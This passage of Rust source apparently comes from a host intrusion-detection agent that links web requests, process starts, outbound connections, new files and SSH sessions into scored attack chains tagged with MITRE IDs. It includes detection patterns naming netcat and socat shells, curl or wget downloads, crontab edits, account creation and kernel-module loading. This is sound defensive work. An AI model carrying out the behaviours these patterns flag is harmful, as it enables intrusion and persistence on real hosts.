            }
            _ => {
                // no request line yet: honest hole at the worker; `web()` fills it when the line arrives
                ch.gap(&wid, "", "log_delay");
                ch.late = Some((ts, wid.clone()));
            }
        }
        ch.edge(&wid, &sid, "spawns", 0.98, "ebpf_exec");
        if gaps > 0 {
            ch.gap(&wid, &sid, "sensor_lost");
        }
        if let (Some(f), Some(rid)) = (&file_id, &rid) {
            ch.edge(rid, f, "requests", 0.85, "path_match");
            if ch.nodes.iter().any(|x| &x.id == f && x.props.get("pid").is_none()) && !ch.edges.iter().any(|e| &e.to == f && e.kind == "writes") {
                ch.gap(rid, f, "file_origin_unknown");
            }
        }
        if file_id.is_some() {
            ch.kind_add("file");
        }
        ch.pidmap.insert(p.ppid, wid);
        ch.pidmap.insert(pid, sid);
        let mut score = 3;
        if let Some((w, _)) = &picked {
            ch.link(Link { t: w.ts_ms, kind: "web", text: format!("{} {} -> {} ({} B) from {}", w.method, scrub_path(&w.path), w.status, w.size, w.ip) }, false);
            score += if w.status < 300 || w.status >= 500 { 2 } else { 1 };
            ch.kind_add("web");
        }
        ch.link(Link { t: ts, kind: "exec", text: format!("{} -> {} {}", p.pcomm, base, p.args.chars().take(200).collect::<String>()) }, false);
        ch.score += score * vf;
        ch.kind_add("exec");
        self.chains.insert(idx, ch.clone());
        if let Some(node) = self.procs.get_mut(&pid) {
            node.root = Some(idx);
        }
        Some(ch)
    }

    /// parent of a process: from the programs this correlator saw start, else from the process table
    fn parent_of(&self, pid: u32) -> Option<(String, u32)> {
        match self.procs.get(&pid) {
            Some(n) => Some((n.p.pcomm.clone(), n.p.ppid)),
            None => parent_of_table(pid),
        }
    }

    /// A confirmed SSH login: the root of a session chain (see `note_login`)
    pub fn login(&mut self, ts_ms: i64, spid: u32, user: &str, ip: &str, method: &str) -> Vec<Chain> {
        self.age(ts_ms);
        if spid <= 1 {
            return vec![];
        }
        let id = format!("s{spid}-{ts_ms}");
        if self.ids.insert(id.clone(), ts_ms).is_some() {
            return vec![];
        }
        if self.sessions.len() >= MAX_SESSIONS {
            if let Some(old) = self.sessions.iter().min_by_key(|(_, x)| x.ts).map(|(k, _)| *k) {
                if let Some(x) = self.sessions.remove(&old) {
                    self.chains.remove(&x.idx);
                }
            }
        }
        let mut ch = Chain { id, confidence: 1.0, ..Default::default() };
        let mut props = json!({"user": scrub(user, 64), "ip": ip_text(ip).unwrap_or_default(), "method": short_method(method), "session_pid": spid});
        // 0.9.21: audit session id, login uid and terminal of the session (read once from /proc; absent where the kernel has none)
        // only while the session model is on (the scan reads all of /proc and this runs under the chain lock)
        let found = if crate::session::active() { crate::session::scan_session_process(spid as i32) } else { None };
        if let (Some(o), Some(f)) = (props.as_object_mut(), found.as_ref()) {
            if f.ses != 0 {
                o.insert("ses".into(), json!(f.ses));
                o.insert("auid".into(), json!(f.auid));
            }
            if !f.tty.is_empty() {
                o.insert("tty".into(), json!(f.tty));
            }
        }
        // the journal delivers the log line up to a second late (measured: 0.45 s): the login stands one second before the time it was noticed,
        // so that it comes before the first program of the session in the story (the time is no longer exact: `inferred`)
        let lid = ch.node(Spec::new("login", ts_ms - 1_000, "inferred", "sshd_log", props).at("TA0001", "T1078").conf(1.0).outcome("succeeded", "sshd_log"));
        ch.kind_add("login");
        ch.score = 1;
        ch.link(Link { t: ts_ms, kind: "login", text: format!("ssh login of {} from {}", scrub(user, 64), ip_text(ip).unwrap_or_default()) }, false);
        let idx = self.next_chain;
        self.next_chain += 1;
        self.chains.insert(idx, ch.clone());
        // 0.9.21 RC3 (M24): the process numbers of the sensor (kernel, initial PID namespace) are those of /proc only when the agent runs in the
        // initial namespace itself. In a container with its own PID namespace (systemd container, `docker run` without --pid=host) the journal and
        // /proc name the session process by the number inside the container, the sensor names every program by the host's number: such a session
        // is NOT verifiable, it is found by user and time (`session_by_user`) like a session whose process is not there at all.
        let st = proc_stat(spid).filter(|(c, _)| c.starts_with("sshd")).filter(|_| !foreign_pid_namespace());
        self.sessions.insert(spid, Sess { idx, ts: ts_ms, login: lid, ids: audit_ids(spid), uid: uid_of_name(user), verified: st.is_some(), start: st.map(|s| s.1), first_done: false });
        SESS_OPEN.store(true, Ordering::Relaxed);
        self.sess_memo.clear();
        vec![ch]
    }

    /// Programs and connections that were seen shortly BEFORE the login was known: those below the new session join its chain, in the order
    /// of their time. Everything else is left alone (it was judged when it happened).
    fn replay(&mut self, mut back: Vec<Recent>) -> Vec<Chain> {
        back.sort_by_key(|r| r.ts());
        let mut out: Vec<Chain> = Vec::new();
        for r in back {
            let got = match r {
                Recent::Exec { ts, pid, ppid, uid, comm, pcomm, file, args, cgroup } => {
                    let below = self.procs.get(&ppid).is_some_and(|n| n.root.is_some()) || self.session_of(ppid).is_some() || self.session_by_user(&pcomm, Some(uid), ts, ppid, base_of(&file)).is_some();
                    if !below || self.procs.contains_key(&pid) {
                        continue;
                    }
                    let args = redact_args(base_of(&file), &args);
                    self.exec(Proc { ts_ms: ts, pid, ppid, uid: Some(uid), comm, pcomm, file, args, cgroup, container: container_of(pid) })
                }
                Recent::Conn(c) => self.conn(c),
            };
            // the last state of each chain is enough
            for c in got {
                match out.iter_mut().find(|x| x.id == c.id) {
                    Some(x) => *x = c,
                    None => out.push(c),
                }
            }
        }
        out
    }

    /// The session (pid of the sshd session process) a program with parent `ppid` belongs to: the parents are followed up
    /// `SESSION_STEPS` levels (the process table of the correlator, else the one of the agent). Remembered for `SESSION_MEMO_MS`.
    fn session_of(&mut self, ppid: u32) -> Option<u32> {
        if self.sessions.is_empty() || ppid <= 1 {
            return None;
        }
        if let Some((t, r)) = self.sess_memo.get(&ppid) {
            if self.now_ms - *t < SESSION_MEMO_MS {
                return *r;
            }
        }
        let mut cur = ppid;
        let mut found = None;
        // the kernel's own process table is read only where the pid numbers of the log are the ones of this namespace (an sshd session
        // process that is really there): in another pid namespace `/proc/<pid>` is another process
        let kernel_pids = self.sessions.values().any(|x| x.verified);
        for _ in 0..SESSION_STEPS {
            if self.session_alive(cur) {
                found = Some(cur);
                break;
            }
            if let Some(sp) = self.member_live(cur) {
                found = Some(sp);
                break;
            }
            // the program table of the correlator, the process table of the agent, else the kernel itself (sshd's session child is a
            // fork without exec: no sensor event, and a fresh fork is not in the table yet)
            match self.parent_of(cur).map(|(_, up)| up).or_else(|| if kernel_pids { proc_ppid(cur) } else { None }) {
                Some(up) if up > 1 && up != cur => cur = up,
                _ => break,
            }
        }
        if self.sess_memo.len() < 4_096 {
            self.sess_memo.insert(ppid, (self.now_ms, found));
        }
        found
    }

    /// The session a program belongs to when its parents do not lead to the session process: the first program of a session is a child of the
    /// user process of sshd (`pcomm` starts with `sshd`) and runs as the person who logged in, within seconds of the login. Where the
    /// process numbers of the log and of the sensor are not the same (an agent in a container or another process namespace than sshd) this is the
    /// only link; the programs below it follow by their own parents.
    ///
    /// This link is weak and is therefore kept narrow (0.9.21 review M1): only for a session whose pid is NOT of this pid namespace
    /// (`!verified`: where it is, the parents carry); only for the first program, once per session; the program is not an sshd process itself
    /// (the monitor of ANOTHER connection starts as `sshd`/`sshd-session` with the same user and is never "the first program"; `base` empty =
    /// not known yet, the pre-check of the sensor); its parent did not start after the login was logged (a connection that begins after the
    /// login is not the one that logged in); and exactly ONE session of that user is open in the window: with two (an administrator who
    /// connects 20 seconds later is one of them if he failed enough times) nothing is assigned rather than the younger one.
    fn session_by_user(&self, pcomm: &str, uid: Option<u32>, ts: i64, ppid: u32, base: &str) -> Option<u32> {
        let uid = uid?;
        if !pcomm.starts_with("sshd") || base.starts_with("sshd") {
            return None;
        }
        let mut near = self.sessions.iter().filter(|(_, x)| x.uid == Some(uid) && ts >= x.ts - FIRST_BACK_MS && ts - x.ts <= FIRST_AFTER_MS);
        let (sp, x) = near.next()?;
        if near.next().is_some() || x.verified || x.first_done {
            return None;
        }
        // the parent (the user process of sshd) was started after the login line: another connection
        let parent_start = self.procs.get(&ppid).map(|n| n.p.ts_ms).or_else(|| recent_exec_ts(ppid));
        if parent_start.is_some_and(|t| t > x.ts + FIRST_PARENT_SLACK_MS) {
            return None;
        }
        Some(*sp)
    }

    /// the session that an orphaned program (parent = init) belongs to by the audit ids of its own process (only where the pid numbers are
    /// those of this namespace)
    fn session_by_ids(&self, pid: u32) -> Option<u32> {
        if self.sessions.values().all(|x| x.ids.is_none() || !x.verified) {
            return None;
        }
        let ids = audit_ids(pid)?;
        self.sessions.iter().find(|(_, x)| x.verified && x.ids == Some(ids)).map(|(k, _)| *k)
    }

    /// the session process is alive and still the same process (a pid that is given out again after the end of the session is not it)
    fn session_alive(&mut self, pid: u32) -> bool {
        let Some(x) = self.sessions.get(&pid) else { return false };
        if !x.verified {
            return true;
        }
        let same = match (proc_stat(pid), x.start) {
            (Some((c, s)), Some(t)) => c.starts_with("sshd") && s == t,
            _ => false,
        };
        if !same {
            self.close_session(pid);
        }
        same
    }

    /// the session ended: its programs are no longer joined (the chain stays as it is: it is reported from the sender)
    fn close_session(&mut self, pid: u32) {
        self.sessions.remove(&pid);
        self.members.retain(|_, m| m.sp != pid);
        self.sess_memo.clear();
    }

    /// the session a known member of a session belongs to; a member whose start time changed, or that was idle too long and cannot be verified,
    /// is dropped (the pid is somebody else now)
    fn member_live(&mut self, pid: u32) -> Option<u32> {
        let m = self.members.get(&pid)?;
        let (sp, start, last) = (m.sp, m.start, m.last);
        let alive = self.sessions.contains_key(&sp)
            && match start {
                Some(t) => proc_stat(pid).is_some_and(|(_, s)| s == t),
                None => self.now_ms - last < MEMBER_IDLE_MS,
            };
        // the session process itself must still be the sshd it was (closes the session where it is not)
        if !alive || !self.session_alive(sp) {
            self.members.remove(&pid);
            self.sess_memo.clear();
            return None;
        }
        let now = self.now_ms;
        if let Some(m) = self.members.get_mut(&pid) {
            m.last = now;
        }
        Some(sp)
    }

    /// a program ended (sensor): its entry is forgotten; the end of a session process (verified: the pid is of this namespace) ends the session
    pub fn exit(&mut self, pid: u32) {
        if self.members.remove(&pid).is_some() {
            self.sess_memo.clear();
        }
        // the old table entry must not stand in for a process that starts under this pid later (a fork without exec has no entry of its own)
        if self.procs.get(&pid).is_some_and(|n| n.root.is_none()) {
            self.procs.remove(&pid);
            self.sess_memo.clear();
        }
        if self.sessions.get(&pid).is_some_and(|x| x.verified) {
            self.close_session(pid);
        }
        if self.sessions.is_empty() {
            SESS_OPEN.store(false, Ordering::Relaxed);
        }
    }

    /// a program of an SSH session: the step is recorded when it is a tool of the story (or the shell the login started); its
    /// children are recorded whatever they are (`inherited` path of `exec`)
    fn session_exec(&mut self, sp: u32, p: &Proc) -> Vec<Chain> {
        let Some(sess) = self.sessions.get(&sp) else { return vec![] };
        let (idx, login) = (sess.idx, sess.login.clone());
        let base = base_of(&p.file).to_string();
        let shell = matches!(base.as_str(), "sh" | "bash" | "dash" | "zsh");
        // the parents of later programs: sshd's user process, shells, tools (a bounded table)
        if (shell || base.starts_with("sshd") || TOOLS.contains(&base.as_str()) || SESSION_TOOLS.contains(&base.as_str())) && self.members.len() < 2_048 {
            // the start time from the kernel makes the entry verifiable later (only when the name there is the name here: the agent may
            // live in another pid namespace than the sensor)
            let want: String = p.comm.chars().take(15).collect();
            let start = proc_stat(p.pid).filter(|(c, _)| !want.is_empty() && *c == want).map(|s| s.1);
            self.members.insert(p.pid, Member { sp, ppid: p.ppid, ts: p.ts_ms, last: p.ts_ms, start });
        }
        let tool = TOOLS.iter().any(|t| base == *t || (t.starts_with("python") && base.starts_with("python"))) || SESSION_TOOLS.contains(&base.as_str());
        // the login shell (no arguments) is the anchor of the story, it adds no weight; `bash -c ...` is a command
        let login_shell = shell && p.args.trim().is_empty();
        if !tool {
            return vec![];
        }
        let vf = self.vuln_factor.max(1);
        let Some(ch) = self.chains.get_mut(&idx) else {
            self.sessions.remove(&sp);
            return vec![];
        };
        let sid = ch.node(process_spec(p));
        if sid.is_empty() {
            return vec![];
        }
        match ch.pidmap.get(&p.ppid).cloned() {
            Some(par) => ch.edge(&par, &sid, "spawns", 0.98, "ebpf_exec"),
            None => ch.edge(&login, &sid, "authenticates", 0.9, "sshd_tree"),
        }
        ch.pidmap.insert(p.pid, sid);
        ch.kind_add("exec");
        if !login_shell {
            ch.score += 2 * vf;
        }
        ch.link(Link { t: p.ts_ms, kind: "exec", text: format!("{} -> {} {}", p.pcomm, base, p.args.chars().take(200).collect::<String>()) }, false);
        let out = ch.clone();
        // the login shell itself is no root: the programs it starts are recorded only when they are tools of the story
        if !login_shell {
            if let Some(node) = self.procs.get_mut(&p.pid) {
                node.root = Some(idx);
            }
        }
        vec![out]
    }

    pub fn exec(&mut self, p: Proc) -> Vec<Chain> {
        self.age(p.ts_ms);
        let pid = p.pid;
        let p_ppid = p.ppid;
        // a pid that starts a program below ANOTHER parent (or before the entry was made) is not the member we know: the old pid was given out
        // again (M2). The same pid under the same parent is the same process that runs another program (`sh -c cmd` replaced by `cmd`).
        if self.members.get(&pid).is_some_and(|m| m.ppid != p.ppid || p.ts_ms + 2_000 < m.ts) {
            self.members.remove(&pid);
            self.sess_memo.clear();
        }
        if self.sessions.get(&pid).is_some_and(|x| x.verified && p.ts_ms > x.ts + FIRST_PARENT_SLACK_MS) {
            self.close_session(pid);
        }
        let (p_pcomm, p_uid, p_ts, p_file) = (p.pcomm.clone(), p.uid, p.ts_ms, p.file.clone());
        // the same process runs another program (`sh -c cmd` replaced by `cmd`): the node keeps its place in the chain and
        // its description follows - a second exec of one pid is not a second attack
        if let Some(ri) = self.procs.get(&pid).filter(|n| n.root.is_some() && n.p.ppid == p.ppid && p.ts_ms - n.p.ts_ms < NET_WINDOW_MS).and_then(|n| n.root) {
            let mut grown = None;
            if let Some(ch) = self.chains.get_mut(&ri) {
                if let Some(nid) = ch.pidmap.get(&pid).cloned() {
                    let s = process_spec(&p);
                    if let (Some(node), Value::Object(props)) = (ch.nodes.iter_mut().find(|n| n.id == nid), s.props) {
                        node.props = props;
                        node.phase = s.phase;
                        node.mitre = s.mitre;
                        grown = Some(ch.clone());
                    }
                }
            }
            if let Some(n) = self.procs.get_mut(&pid) {
                n.p = p;
            }
            return grown.into_iter().collect();
        }
        // a child of a process that started a chain belongs to it
        let inherited = self.procs.get(&p.ppid).and_then(|n| n.root);
        let web_parent = is_web_comm(&p.pcomm) || (is_php_cli_comm(&p.pcomm) && php_under_web(p.ppid, &|q| self.parent_of(q)));
        let base = p.file.rsplit('/').next().unwrap_or("");
        let tool = TOOLS.iter().any(|t| base == *t || (t.starts_with("python") && base.starts_with("python")));
        let child = if inherited.is_some() { Some(p.clone()) } else { None };
        self.procs.insert(pid, Node { p, root: inherited });
        if let (Some(ri), Some(c)) = (inherited, child) {
            // a program started by a program of the chain: a node below its parent
            if let Some(ch) = self.chains.get_mut(&ri) {
                let before = ch.nodes.len() + ch.dropped as usize;
                let sid = ch.node(process_spec(&c));
                match ch.pidmap.get(&c.ppid).cloned() {
                    Some(par) if !sid.is_empty() => ch.edge(&par, &sid, "spawns", 0.98, "ebpf_exec"),
                    _ if !sid.is_empty() => ch.gap(&sid, "", "parent_unknown"),
                    _ => {}
                }
                if !sid.is_empty() {
                    ch.pidmap.insert(c.pid, sid);
                }
                ch.kind_add("exec");
                // 0.9.21 RC3 (M24): `ssh host "cmd; cmd"` runs everything below ONE `bash -c` that is itself a root of the session chain, so the tools
                // are children of a recorded program and came in without weight: the chain stayed at the score of the shell and never became an
                // incident. In a session chain a tool of the story weighs as it does when the shell is the login shell (bounded).
                let cb = base_of(&c.file);
                if ch.kinds.contains(&"login") && ch.nodes.len() + ch.dropped as usize > before && ch.score < SESSION_SCORE_CAP && (TOOLS.contains(&cb) || SESSION_TOOLS.contains(&cb) || cb.starts_with("python")) {
                    ch.score += 2 * self.vuln_factor.max(1);
                }
                if ch.nodes.len() + ch.dropped as usize > before {
                    return vec![ch.clone()];
                }
            }
            return vec![];
        }
        if web_parent && tool {
            return self.try_root(pid).into_iter().collect();
        }
        // below an sshd session (0.9.21): a step of the story of the login
        if !self.sessions.is_empty() {
            let mut sess = self.session_of(p_ppid).or_else(|| if p_ppid == 1 { self.session_by_ids(pid) } else { None });
            if sess.is_none() {
                // the weak link by user and time: once per session
                let by_user = self.session_by_user(&p_pcomm, p_uid, p_ts, p_ppid, base_of(&p_file));
                if let Some(x) = by_user.and_then(|sp| self.sessions.get_mut(&sp)) {
                    x.first_done = true;
                }
                sess = by_user;
            }
            if let Some(sp) = sess {
                if let Some(q) = self.procs.get(&pid).map(|n| n.p.clone()) {
                    return self.session_exec(sp, &q);
                }
            }
        }
        vec![]
    }

    pub fn conn(&mut self, c: Conn) -> Vec<Chain> {
        self.age(c.ts_ms);
        // the process itself, or - when it has not exec'd yet (fork + redirect, then exec) - its parent
        let (ri, from_pid, exact) = match self.procs.get(&c.pid).and_then(|n| n.root) {
            Some(r) => (r, c.pid, true),
            None => match self.procs.get(&c.ppid).filter(|_| c.ppid != 0).and_then(|n| n.root) {
                Some(r) => (r, c.ppid, false),
                None => return vec![],
            },
        };
        let Some(ch) = self.chains.get_mut(&ri) else { return vec![] };
        // a session chain lives for hours: a connection counts when it follows the start of ITS program closely
        let start = if ch.kinds.contains(&"login") {
            ch.pidmap.get(&from_pid).and_then(|id| ch.nodes.iter().find(|n| &n.id == id)).map(|n| n.ts).unwrap_or(c.ts_ms)
        } else {
            ch.links.iter().find(|l| l.kind == "exec").map(|l| l.t).unwrap_or(c.ts_ms)
        };
        if c.ts_ms - start > NET_WINDOW_MS || is_private(&c.dst) {
            return vec![];
        }
        let text = format!("{} -> {}:{}/{}", c.comm, c.dst, c.port, if c.udp { "udp" } else { "tcp" });
        // bounded and cheap (M2): a port scan from a web shell makes thousands of distinct connections. After `MAX_NET` of them
        // the rest only counts as "left out" (the `more` node); the chain is copied for the report only at powers of two.
        if ch.net_seen.len() >= MAX_NET && !ch.net_seen.contains(&text) {
            ch.dropped = ch.dropped.saturating_add(1);
            return if milestone(ch.dropped) { vec![ch.clone()] } else { vec![] };
        }
        if !ch.net_seen.insert(text.clone()) {
            return vec![];
        }
        ch.link(Link { t: c.ts_ms, kind: "net", text }, false);
        ch.kind_add("net");
        // the first connections weigh; a scan does not push the score without bound
        if ch.net_seen.len() <= 8 {
            ch.score += 3 * self.vuln_factor.max(1);
        }
        // the node: a connection attempt seen by the kernel; whether it was established is not known (`unknown`)
        let mitre = if c.udp || matches!(c.comm.as_str(), "nc" | "ncat" | "netcat" | "socat") { "T1095" } else { "T1071" };
        let spec = Spec::new(
            "connection",
            c.ts_ms,
            "exact",
            "ebpf_connect",
            json!({"pid": c.pid, "comm": scrub(&c.comm, 64), "ip": ip_text(&c.dst).unwrap_or_default(), "port": c.port, "proto": if c.udp { "udp" } else { "tcp" }}),
        )
        .at("TA0011", mitre)
        .conf(0.98);
        let cid = ch.node(spec);
        if let Some(par) = ch.pidmap.get(&from_pid).cloned() {
            ch.edge(&par, &cid, "connects", if exact { 0.98 } else { 0.9 }, "ebpf_connect");
        }
        vec![ch.clone()]
    }

    pub fn file(&mut self, ts_ms: i64, path: &str, pid: u32, exe: &str) -> Vec<Chain> {
        self.file_ex(ts_ms, path, pid, exe, &[])
    }

    pub fn file_ex(&mut self, ts_ms: i64, path: &str, pid: u32, exe: &str, lineage: &[String]) -> Vec<Chain> {
        self.age(ts_ms);
        let path: String = path.chars().take(200).collect();
        self.files.push_back((ts_ms, path.clone(), pid));
        let spath = scrub_file(&path, 300);
        let vf = self.vuln_factor.max(1);
        let mut out = Vec::new();
        let mut claimed = false;
        // a new file within the window after a request that started a chain belongs to that chain - unless the writer is
        // known and not part of it
        for ch in self.chains.values_mut() {
            let web_t = ch.start_ms();
            if !(ts_ms >= web_t - 500 && ts_ms - web_t <= NET_WINDOW_MS) || ch.file_node(&spath).is_some() {
                continue;
            }
            let mut writer = if pid != 0 { ch.pidmap.get(&pid).cloned().map(|w| (w, 0.95, "fanotify_pid")) } else { None };
            // the pid numbers may differ (namespaces): the writer is found by its name and its parents
            if writer.is_none() && !lineage.is_empty() {
                writer = ch.lineage_node(lineage, ts_ms).map(|w| (w, 0.8, "fanotify_lineage"));
            }
            if pid != 0 && writer.is_none() {
                continue;
            }
            // M7: a file without a known writer (inotify, scan: pid 0) is NOT attached by time alone - any file that appears in a
            // web folder within a minute of a chain would turn an ordinary chain into a critical one. It must be named by the
            // chain itself: a request path that points at it, or a program of the chain whose command line names it. And it stays
            // weak: edge 0.4, a gap, a small score, and it does not add the kind `file` (so it never makes the chain critical).
            let origin = if writer.is_none() { ch.names_file(&path, ts_ms) } else { None };
            if writer.is_none() && origin.is_none() {
                continue;
            }
            let fid = ch.node(file_spec(ts_ms, &spath, pid, exe));
            if fid.is_empty() {
                // the chain is full: counted in `dropped`, copied for the report only at powers of two
                claimed = true;
                if milestone(ch.dropped) {
                    out.push(ch.clone());
                }
                continue;
            }
            ch.link(Link { t: ts_ms, kind: "file", text: format!("new file {path}") }, false);
            match (writer, origin) {
                (Some((w, conf, src)), _) => {
                    ch.edge(&w, &fid, "writes", conf, src);
                    ch.kind_add("file");
                    ch.score += 3 * vf;
                }
                (None, Some(o)) => {
                    ch.edge(&o, &fid, "follows", 0.4, "timing");
                    ch.gap(&o, &fid, "no_writer_pid");
                    ch.score += 1;
                }
                (None, None) => {}
            }
            out.push(ch.clone());
        }
        if !out.is_empty() || claimed || noisy_path(&path) || exe_is_foreign_writer(exe) {
            return out;
        }
        // no chain yet: the upload request that made the file is logged when it ENDS, a moment after the write. If that line was read
        // already (the file event can lag behind it), the chain opens now; else the file waits for it (`web()`), also without sensors
        let up = self
            .web
            .iter()
            .filter(|w| matches!(w.method.as_str(), "POST" | "PUT") && (200..400).contains(&w.status) && w.ts_ms >= ts_ms - TOL_MS && w.ts_ms <= ts_ms + LATE_MS)
            .min_by_key(|w| (w.ts_ms - ts_ms).abs())
            .cloned();
        if let Some(w) = up {
            if let Some(ch) = self.upload_chain(&w, &[(ts_ms, path, pid, exe.to_string())]) {
                out.push(ch);
            }
            return out;
        }
        if self.pending_files.len() >= 64 {
            self.pending_files.pop_front();
        }
        self.pending_files.push_back((ts_ms, path, pid, exe.to_string()));
        out
    }

    /// A measure of the agent concerns the chains whose request came from `ip` or whose file is `path`
    pub fn action(&mut self, ts_ms: i64, kind: &str, ip: &str, path: &str, ok: bool, affects: &str) -> Vec<Chain> {
        self.age(ts_ms);
        let ip = ip_text(ip);
        let mut out = Vec::new();
        for ch in self.chains.values_mut() {
            let by_ip = ip.as_deref().and_then(|ip| ch.nodes.iter().find(|n| n.kind == "request" && n.props.get("ip").and_then(|v| v.as_str()) == Some(ip)).map(|n| n.id.clone()));
            let by_file = if path.is_empty() { None } else { ch.file_node(path).map(|n| n.id.clone()) };
            let Some(target) = by_ip.or(by_file) else { continue };
            if ch.nodes.iter().any(|n| n.kind == "action" && n.ts == ts_ms && n.props.get("action").and_then(|v| v.as_str()) == Some(kind)) {
                continue;
            }
            let phase = ch.nodes.iter().find(|n| n.id == target).map(|n| n.phase).unwrap_or("");
            let who = if ip.is_some() { ip.clone().unwrap_or_default() } else { scrub_file(path, 300) };
            let spec = Spec::new(
                "action",
                ts_ms,
                "exact",
                "action_result",
                json!({"action": scrub(kind, 64), "target": who, "result": if ok { "ok" } else { "failed" }, "affects": scrub(affects, 8)}),
            )
            .at(phase, "")
            .outcome(if ok { "succeeded" } else { "unknown" }, if ok { "action_result" } else { "" });
            let aid = ch.node(spec);
            // the measure answers a step; it does not change what the step did before: the edge says which step it concerns
            ch.edge(&aid, &target, "blocks", if ok { 0.9 } else { 0.3 }, "action_result");
            ch.kind_add("action");
            out.push(ch.clone());
        }
        out
    }
}

fn exe_is_web_worker(exe: &str) -> bool {
    let b = base_of(exe);
    is_web_comm(b)
}

/// a writer that is known and clearly no web worker (a package manager, an editor, a deploy tool): not an upload
fn exe_is_foreign_writer(exe: &str) -> bool {
    let b = base_of(exe);
    !b.is_empty() && !exe_is_web_worker(exe) && matches!(b, "dpkg" | "apt" | "apt-get" | "rpm" | "yum" | "dnf" | "composer" | "git" | "rsync" | "vim" | "nano" | "scp" | "sftp-server" | "unzip" | "tar" | "wp")
}

fn file_spec(ts: i64, path: &str, pid: u32, exe: &str) -> Spec {
    let mut m = Map::new();
    m.insert("path".into(), json!(scrub_file(path, 300)));
    m.insert("op".into(), json!("create"));
    if pid != 0 {
        m.insert("pid".into(), json!(pid));
    }
    if !exe.is_empty() {
        m.insert("exe".into(), json!(scrub_file(exe, 300)));
    }
    Spec::new("file", ts, "exact", "fim", Value::Object(m)).at("TA0003", "T1505.003").outcome("succeeded", "fim_create")
}

/// An alarm needs at least two kinds of links and a minimum score (otherwise it stays a note)
pub fn is_incident(c: &Chain) -> bool {
    if c.kinds.len() < 2 || c.score < 5 {
        return false;
    }
    // an SSH session (0.9.21 review M3): `bash -c` and `sudo` alone are an administrator's day. It becomes an incident only with a step that
    // reaches out or settles in: a connection to the outside, a new file, a download, a persistence tool.
    !c.kinds.contains(&"login") || session_reaches_out(c)
}

/// a step of an SSH session chain that goes beyond working on the host: network, file, a download (`curl`/`wget` with a URL), or a tool that
/// makes something stay (`crontab` that changes, `at`, accounts, kernel modules)
fn session_reaches_out(c: &Chain) -> bool {
    if c.kinds.contains(&"net") || c.kinds.contains(&"file") {
        return true;
    }
    c.nodes.iter().filter(|n| n.kind == "process").any(|n| {
        let comm = n.props.get("comm").and_then(|v| v.as_str()).unwrap_or("");
        let argv = n.props.get("argv").and_then(|v| v.as_str()).unwrap_or("");
        match comm {
            "curl" | "wget" => argv.contains("://"),
            "crontab" => !argv.trim().is_empty() && !argv.trim_start().starts_with("-l"),
            "at" | "useradd" | "adduser" | "usermod" | "chpasswd" | "insmod" | "modprobe" => true,
            _ => false,
        }
    })
}

/// the chain is serious enough that the flood brake never drops it: a program started from the web AND it connected out or
/// wrote a file
pub fn is_critical(c: &Chain) -> bool {
    !c.kinds.contains(&"login") && c.kinds.contains(&"exec") && (c.kinds.contains(&"net") || c.kinds.contains(&"file"))
}

/// One report for the central server (`Detection` with the `chain` field)
#[derive(Clone, Debug)]
pub struct Report {
    pub id: String,
    pub json: String,
    pub severity: &'static str,
    pub title: String,
    pub detail: String,
    /// false = the chain was sent before and grew
    pub fresh: bool,
}

/// Flood brake for sending: a chain is sent when new (after 4 s of quiet) and again when it grew (at most every 60 s);
/// at most `MAX_NEW_PER_HOUR` new chains an hour, critical ones never dropped; the rest only counts.
#[derive(Default)]
pub struct Sender {
    pending: BTreeMap<String, (Chain, i64, i64)>,
    last_sent: HashMap<String, i64>,
    /// chains whose last report was already critical (an escalation to critical is not held back by `UPDATE_MS`)
    last_crit: std::collections::HashSet<String>,
    hour_start: i64,
    hour_new: u32,
    /// reports of session chains (new and updates) in this hour
    hour_sess: u32,
    pub dropped: u64,
    pub invalid: u64,
    pub sent: u64,
    /// why the last chain could not be sent (for the log of the agent)
    pub last_error: String,
}

pub const QUIET_MS: i64 = 4_000;
/// a chain that keeps growing is still sent after this long
pub const MAX_WAIT_MS: i64 = 15_000;
/// An update of an already reported chain goes out at most this often (0.9.20 review M4: an older central server takes every update as a new
/// event, so the rate stays low; the last state of a grown chain is still sent, at most this long after the previous report)
pub const UPDATE_MS: i64 = 60_000;
pub const MAX_NEW_PER_HOUR: u32 = 30;
/// hard ceiling of new chains an hour, critical ones included (M1): an attacker with a web shell must not be able to make the host
/// report without bound. Beyond it only the counter moves; chains already reported still get their updates.
pub const MAX_NEW_HARD_PER_HOUR: u32 = 300;
/// reports of SSH session chains an hour (new and updates together)
pub const MAX_SESSION_REPORTS_PER_HOUR: u32 = 60;
const MAX_PENDING: usize = 200;

impl Sender {
    /// the chain was merged into another one before it went out: it is not sent under its own name
    pub fn forget(&mut self, id: &str) {
        self.pending.remove(id);
    }

    /// a chain appeared or grew
    pub fn offer(&mut self, c: &Chain, now: i64) {
        if !is_incident(c) {
            return;
        }
        if self.pending.len() >= MAX_PENDING && !self.pending.contains_key(&c.id) {
            self.dropped += 1;
            return;
        }
        let first = self.pending.get(&c.id).map_or(now, |p| p.2);
        self.pending.insert(c.id.clone(), (c.clone(), now, first));
    }

    /// reports that are due now
    pub fn take(&mut self, now: i64, sensor: &str) -> Vec<Report> {
        if now - self.hour_start >= 3_600_000 {
            self.hour_start = now;
            self.hour_new = 0;
            self.hour_sess = 0;
        }
        if self.last_sent.len() > 1_000 {
            self.last_sent.retain(|_, t| now - *t < 3_600_000);
            let keep = &self.last_sent;
            self.last_crit.retain(|id| keep.contains_key(id));
        }
        let due: Vec<String> = self
            .pending
            .iter()
            .filter(|(id, (c, changed, first))| (now - *changed >= QUIET_MS || now - *first >= MAX_WAIT_MS) && self.last_sent.get(*id).map_or(true, |t| now - *t >= UPDATE_MS || (is_critical(c) && !self.last_crit.contains(*id))))
            .map(|(id, _)| id.clone())
            .collect();
        let mut v = Vec::new();
        for id in due {
            let Some((c, _, _)) = self.pending.remove(&id) else { continue };
            let fresh = !self.last_sent.contains_key(&id);
            if fresh && (self.hour_new >= MAX_NEW_HARD_PER_HOUR || (self.hour_new >= MAX_NEW_PER_HOUR && !is_critical(&c))) {
                self.dropped += 1;
                continue;
            }
            // an SSH session is typed by a person and can be long: its own ceiling, whatever the chain does (new reports and updates)
            let session = c.kinds.contains(&"login");
            if session && self.hour_sess >= MAX_SESSION_REPORTS_PER_HOUR {
                self.dropped += 1;
                continue;
            }
            let json = match c.wire_try(sensor) {
                Ok(j) => j,
                Err(e) => {
                    self.invalid += 1;
                    self.last_error = format!("{}: {e}", c.id);
                    continue;
                }
            };
            if fresh {
                self.hour_new += 1;
            }
            self.last_sent.insert(id.clone(), now);
            if session {
                self.hour_sess += 1;
            }
            if is_critical(&c) {
                self.last_crit.insert(id.clone());
            }
            self.sent += 1;
